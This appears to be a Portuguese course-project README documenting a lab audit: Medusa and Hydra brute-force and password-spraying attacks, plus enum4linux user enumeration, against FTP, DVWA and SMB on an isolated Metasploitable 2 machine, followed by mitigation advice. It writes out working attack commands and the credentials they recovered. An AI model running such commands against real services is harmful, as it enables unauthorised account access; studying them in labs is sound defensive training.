# 🔐 Ataques de Força Bruta com Kali Linux, Medusa e Hydra

> Projeto prático de auditoria de segurança em ambiente controlado, simulando ataques de
> força bruta e password spraying contra os serviços **FTP**, **Web (DVWA)** e **SMB**,
> com análise das vulnerabilidades e recomendações de mitigação.

Desafio de projeto — **DIO** · Trilha de Segurança Cibernética.

---

## ⚠️ Aviso Legal

Todos os testes foram executados em um **laboratório isolado e de minha propriedade**, montado
exclusivamente para fins de estudo. O alvo (Metasploitable 2) é uma máquina **propositalmente
vulnerável**, mantida em uma rede sem acesso à internet ou a qualquer rede externa.

**Nunca** execute estas técnicas contra sistemas de terceiros sem autorização **formal e por
escrito**. No Brasil, acesso não autorizado a dispositivos é crime (Lei nº 12.737/2012 —
"Lei Carolina Dieckmann").

---

## 🧪 Ambiente do Laboratório

| Item | Configuração |
|---|---|
| **Virtualizador** | Oracle VirtualBox |
| **Atacante** | Kali Linux (6 núcleos, 4 GB RAM) |
| **Alvo** | Metasploitable 2 |
| **Rede** | Rede Interna (isolada) `lab` — `10.10.10.0/24` |
| **IP do Kali** | `10.10.10.11` |
| **IP do Metasploitable** | `10.10.10.10` |

### Topologia

```
        ┌─────────────────────┐          Rede Interna "lab"           ┌──────────────────────────┐
        │     KALI LINUX      │            10.10.10.0/24              │     METASPLOITABLE 2     │
        │     (Atacante)      │ ───────────────────────────────────> │        (Alvo)            │
        │    10.10.10.11      │     Medusa · Hydra · enum4linux       │      10.10.10.10         │
        └─────────────────────┘                                      └──────────────────────────┘
                                   (sem acesso à internet/LAN)
```

> A rede foi configurada como **Rede Interna (host-only isolada)** justamente para que o alvo
> vulnerável nunca fique exposto. Essa é a primeira e mais importante medida de segurança do lab.

### Ferramentas utilizadas

- **Medusa** — força bruta paralela em múltiplos serviços (FTP, SMB, etc.).
- **Hydra** — força bruta, usado aqui para o formulário web (módulo HTTP mais flexível).
- **enum4linux** — enumeração de informações de SMB/Samba (usuários, grupos, shares).

---

## 📑 Wordlists

Para o laboratório foram criadas duas listas simples. Em um teste real, usaríamos listas maiores
(ex.: `rockyou.txt`), mas listas curtas tornam a demonstração rápida e didática.

**`users.txt`**
```
root
admin
msfadmin
user
service
postgres
```

**`password.txt`**
```
root
admin
msfadmin
password
password123
123456
```

```bash
printf 'root\nadmin\nmsfadmin\nuser\nservice\npostgres\n' > users.txt
printf 'root\nadmin\nmsfadmin\npassword\npassword123\n123456\n' > password.txt
```

![Criação das wordlists](images/01-wordlists.png)

---

## 1️⃣ Cenário 1 — Força Bruta em FTP (Medusa)

### Comando
```bash
medusa -h 10.10.10.10 -U users.txt -P password.txt -M ftp
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo com a lista de **usuários** |
| `-P` | Arquivo com a lista de **senhas** |
| `-M ftp` | **Módulo** do serviço a atacar (FTP) |

O Medusa testa **cada usuário contra cada senha** (6 × 6 = 36 combinações).

### Resultado
```
ACCOUNT FOUND: [ftp] Host: 10.10.10.10 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ Credencial válida encontrada: **`msfadmin : msfadmin`**

![Força bruta FTP com Medusa](images/02-ftp-medusa.png)

### Por que funcionou
O serviço FTP (vsftpd) aceitava **autenticação por senha sem nenhuma proteção**: sem limite de
tentativas, sem bloqueio de conta e sem atraso entre falhas. Combinado a uma senha fraca e padrão
(`msfadmin`), o ataque teve sucesso em segundos.

---

## 2️⃣ Cenário 2 — Força Bruta em Formulário Web (DVWA + Hydra)

O formulário de login do **DVWA** foi atacado com o Hydra, que tem um módulo HTTP mais flexível
para formulários. O alvo foi a própria página de login (`login.php`).

### Comando
```bash
hydra -L users.txt -P password.txt 10.10.10.10 \
http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

A string entre aspas tem **três partes separadas por `:`**
1. `/dvwa/login.php` — a página de login
2. `username=^USER^&password=^PASS^&Login=Login` — os campos do formulário (`^USER^` e `^PASS^` são substituídos a cada tentativa)
3. `Login failed` — o texto exibido **quando a senha é inválida** (é assim que o Hydra distingue erro de acerto)

### Resultado
```
[80][http-post-form] host: 10.10.10.10   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

✅ Credencial válida encontrada: **`admin : password`**

> Apenas **1** credencial foi reportada (e não as 36), o que confirma que a condição de falha
> (`Login failed`) estava correta — um ponto de atenção clássico em brute force de formulário web.

![Força bruta no login do DVWA com Hydra](images/04-dvwa-hydra.png)

### Por que funcionou
O formulário não possui **proteção contra automação**: não há CAPTCHA, token anti-CSRF no login,
limite de tentativas nem bloqueio temporário. Isso permite testar centenas de combinações por
segundo diretamente contra a página.

---

## 3️⃣ Cenário 3 — Enumeração + Password Spraying em SMB

### Força bruta × Password spraying

| | Força bruta | Password spraying |
|---|---|---|
| **Estratégia** | muitas senhas contra **1** usuário | **1** senha contra **muitos** usuários |
| **Risco de bloqueio** | alto | baixo |
| **Uso típico** | senha específica desconhecida | ambientes com muitos usuários (ex.: AD) |

### 3.1 — Enumeração de usuários (enum4linux)
```bash
enum4linux -U 10.10.10.10
```
O Samba do alvo permite **sessão nula** (sem autenticação) e entrega a lista completa de usuários
do sistema: `msfadmin`, `user`, `root`, `postgres`, `ftp`, `tomcat55`, entre dezenas de outros.

![Enumeração de usuários SMB com enum4linux (parte 1)](images/05-smb-enum4linux1.png)
![Enumeração de usuários SMB com enum4linux (parte 2)](images/05-smb-enum4linux2.png)

### 3.2 — Password spraying (Medusa)
```bash
medusa -h 10.10.10.10 -U users.txt -p msfadmin -M smbnt
```

| Parâmetro | Significado |
|---|---|
| `-U users.txt` | Lista de **usuários** a pulverizar |
| `-p msfadmin` | **Uma única senha** (minúsculo) — é o que caracteriza o *spraying* |
| `-M smbnt` | Módulo SMB do Medusa |

### Resultado
```
ACCOUNT FOUND: [smbnt] Host: 10.10.10.10 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

✅ Credencial válida encontrada: **`msfadmin : msfadmin`** — com **acesso administrativo** (`ADMIN$`).

![Password spraying SMB com Medusa](images/06-smb-medusa-spraying.png)

### Por que funcionou
Duas falhas combinadas: **sessão nula habilitada** (permitiu enumerar todos os usuários sem senha)
e **senha fraca/padrão**. Com a lista de usuários em mãos, pulverizar uma senha comum levou a um
acesso privilegiado.

---

## 🛡️ Recomendações de Mitigação

### Gerais (valem para todos os serviços)
- **Senhas fortes** e uma **política de complexidade** (tamanho mínimo, caracteres variados).
- **Bloqueio de conta** após N tentativas falhas (*account lockout*).
- **Rate limiting** / atraso progressivo entre tentativas.
- **Autenticação multifator (MFA)** sempre que possível.
- **Monitoramento e alertas** para múltiplas falhas de login (detecção de brute force).
- **Desabilitar serviços e contas** que não são usados.

### FTP
- Substituir FTP por **SFTP/FTPS** (com criptografia).
- Desativar login anônimo e restringir por IP.
- Usar **fail2ban** para banir IPs com muitas falhas.

### Web (DVWA / formulários)
- **CAPTCHA** e **token anti-CSRF** no formulário de login.
- Limite de tentativas por IP/usuário e bloqueio temporário.
- Mensagens de erro **genéricas** (não revelar se o usuário existe).
- WAF (*Web Application Firewall*) para barrar automação.

### SMB
- **Desabilitar sessões nulas** (`restrict anonymous`), impedindo a enumeração de usuários.
- Manter o Samba **atualizado** (a versão do Metasploitable é obsoleta).
- Segmentar a rede e restringir o acesso ao SMB por firewall.

---

## 🎓 Conclusão / Aprendizados

- A etapa mais importante de um ataque não é o "hack" em si, mas a **enumeração**: descobrir
  serviços, versões e usuários. No cenário SMB, a enumeração anônima entregou metade do trabalho.
- **Força bruta e password spraying** exploram o mesmo elo fraco — **senhas previsíveis** somadas
  à **ausência de controles** (bloqueio, rate limit, MFA).
- Cada ferramenta tem seu ponto forte: **Medusa** foi direto para FTP e SMB; para o **formulário
  web**, o **Hydra** ofereceu um módulo HTTP mais prático.
- A defesa é feita em **camadas**: isolar a rede, endurecer a configuração dos serviços, impor
  senhas fortes e monitorar tentativas de acesso.

---

## 📂 Estrutura do Repositório

```
desafio-medusa/
├── README.md
├── users.txt
├── password.txt
└── images/
    ├── 01-wordlists.png
    ├── 02-ftp-medusa.png
    ├── 04-dvwa-hydra.png
    ├── 05-smb-enum4linux1.png
    ├── 05-smb-enum4linux2.png
    └── 06-smb-medusa-spraying.png
```
